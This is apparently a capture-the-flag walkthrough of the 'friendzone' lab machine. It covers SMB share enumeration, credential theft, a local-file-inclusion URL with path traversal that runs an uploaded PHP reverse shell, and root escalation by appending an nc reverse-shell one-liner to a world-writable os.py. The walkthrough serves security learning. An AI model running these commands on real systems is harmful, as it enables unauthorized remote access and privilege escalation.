1. Do a full nmap scan, you will find the following ports open.

![](https://gitlab.com/lmiyasato/hacking/-/wikis/uploads/8c8904d84d4e9d933f15da9ea1fe4d40/image.png)

2. Do a enum4linux against the target, the smbshares look interesting; shows that the general and development shares are read/writable.

![](https://gitlab.com/lmiyasato/hacking/-/wikis/uploads/303cef8b58ed6c62789754cc4fa78a5f/image.png)

3. Take a look at the general share by using the smbclient command; get a copy of the creds.txt file (Note:  the creds.txt will be used later).  Also note the development share is also writable, this will be used later.

![](https://gitlab.com/lmiyasato/hacking/-/wikis/uploads/26811b86770c837dbf95be4ba8e30d6e/image.png)

4. Going to the friendzone website will show a basic webpage, however interrogating the webpage with tools like dirbuster or gleaning on the page source was not effective.

![](https://gitlab.com/lmiyasato/hacking/-/wikis/uploads/3e284b9b0977cd873a75414a3472829e/image.png)

5. With DNS showing open, it seems to be worth interrogating.  Initially dig does not give out anything useful.

![](https://gitlab.com/lmiyasato/hacking/-/wikis/uploads/2fbcf3e06fc6eb4ce19c59d4d62f9b21/image.png)

6. If you take a look at the friendzone page, the email info will give a clue (info@friendzoneportal.red).  Let’s try that domain.  I don’t remember how I got the friendzone.red domain but I think it was from all that headbanging I did trying to get an initial shell on this box.

![](https://gitlab.com/lmiyasato/hacking/-/wikis/uploads/36b9901f62b6eca142d6a34c55232428/image.png)

7. It you try using the IP address vs the domain name, you will get different results.  Also you will get different results if you use http vs https.  To successfully use the domain name within the web browser, you will need to modify your hosts file:

![](https://gitlab.com/lmiyasato/hacking/-/wikis/uploads/1993e581030d99f2cbad8cffcda83137/image.png)

8. Navigate to the https://administrator1.friendzoneportal.red page, you will get the login screen.  Login with the creds that was downloaded from the “general” smb share.

![](https://gitlab.com/lmiyasato/hacking/-/wikis/uploads/b89876f21d734ecb2d72d94ab92783b5/image.png)

9. After logging in, you will get this page, this should give you a clue.

![](https://gitlab.com/lmiyasato/hacking/-/wikis/uploads/b78f6116524e5cedc155ceaf7b77b214/image.png)

10. Now nagivate to the /dashboard.php page:

![](https://gitlab.com/lmiyasato/hacking/-/wikis/uploads/8590e790c9a4809863f9a95f8c609dc9/image.png)

11. Take a closer look at the last line, replace dashboard.php with that line.  If you look closer, the pagename=timestamp is actually a .php function that displays the line “final access timestamp is…”  To show this, I will take out the image:

![](https://gitlab.com/lmiyasato/hacking/-/wikis/uploads/9cc4c5d1377fbd45194adcde2ba3ff83/image.png)

12. Shown below is the concept that the “timestamp” parameter is actually a php page.  From looking at the previous URL, it shows potential to execute a LFI exploit.

![](https://gitlab.com/lmiyasato/hacking/-/wikis/uploads/3b9fcda21525bd2a120a03079aa61f53/image.png)

13. In the samba “development” share, it shows it is read/writable.  Upload a reverse .php shell.  A sample reverse shell can be easily found on pentestmonkey.net.

![](https://gitlab.com/lmiyasato/hacking/-/wikis/uploads/d3b37a02c6803f70c881feccc9abe18a/image.png)

14. With the shell uploaded, I set the callback port to “1234”, so start a netcat listener to listen on port 1234.

![](https://gitlab.com/lmiyasato/hacking/-/wikis/uploads/1f777ee5c32360403e4e64e0a96149db/image.png)

15. Paste the following URL in: https://administrator1.friendzone.red/dashboard.php?image_id=a.jpg&pagename=../../../../etc/Development/shell  

Note that the context of launching the shell script revolves around knowing the path.  The share name is based on the read/writeable development share, the “shell” without the .php is due to the backend .php code to include the .php extention being passed through.

To find the actual path, the smb enumeration script within nmap was used to find the mounted path from the local target system.

![](https://gitlab.com/lmiyasato/hacking/-/wikis/uploads/d66e3c8a00a0eb48825c1dba7cc918ca/image.png)
![](https://gitlab.com/lmiyasato/hacking/-/wikis/uploads/ac665001c877a9d537390e2052bddbec/image.png)

16. Provided the listener is setup prior to executing the url, you should get shell.  From there obtaining the user flag is trivial.

![](https://gitlab.com/lmiyasato/hacking/-/wikis/uploads/c9ada8e94c4baaf3560f7392447781a6/image.png)
17. Start a simple python web server to transfer a tool called pspy64s to the target system.

![](https://gitlab.com/lmiyasato/hacking/-/wikis/uploads/1f7681568506fa4b2ec57f7352483d56/image.png)

18. Now do a chmod on the pspy64s file and run it for about a minute or two.  About a minute or two later, these processes which is ran by root (UID=0) will show a python script reporter.py is being executed every minute or two.

![](https://gitlab.com/lmiyasato/hacking/-/wikis/uploads/f1be4b2b172df919f7ec965516ad530b/image.png)

19. The reporter.py file is only editable by root but readable by everyone.  It does import the “os” module within python.

![](https://gitlab.com/lmiyasato/hacking/-/wikis/uploads/1b788cd8d2901b77d7e1a2ce16f983f2/image.png)

20. Looking at the file permissions of os.py, it shows it is world writable, therefore allowing us to exploit the reporter.py script by modifying the os.py library import file.

![](https://gitlab.com/lmiyasato/hacking/-/wikis/uploads/5880f5d6768626550c19d2b3c7058f9d/image.png)

21. Inject (append) the following code at the end of the os.py file (I forgot where I got the code from) and be sure to tweak the lhost/lport file ---  Appending the two lines is easier.

	import os
        os.system('rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.14.35 6666>/tmp/f')

![](https://gitlab.com/lmiyasato/hacking/-/wikis/uploads/b8fdc98336f49f83d95b907b8bafdb93/image.png)

22. Copy the code to the target machine, then replace the os.py with the exploitable os.py.

![](https://gitlab.com/lmiyasato/hacking/-/wikis/uploads/d0ce71b4a3ae887a50aa7c3e5d008c45/image.png)

23.  Now start another netcat listener listening on port 4444 (based on screenshot) and wait for root!

![](https://gitlab.com/lmiyasato/hacking/-/wikis/uploads/81cae8923eb07e0c8baf99dee225414b/image.png)
















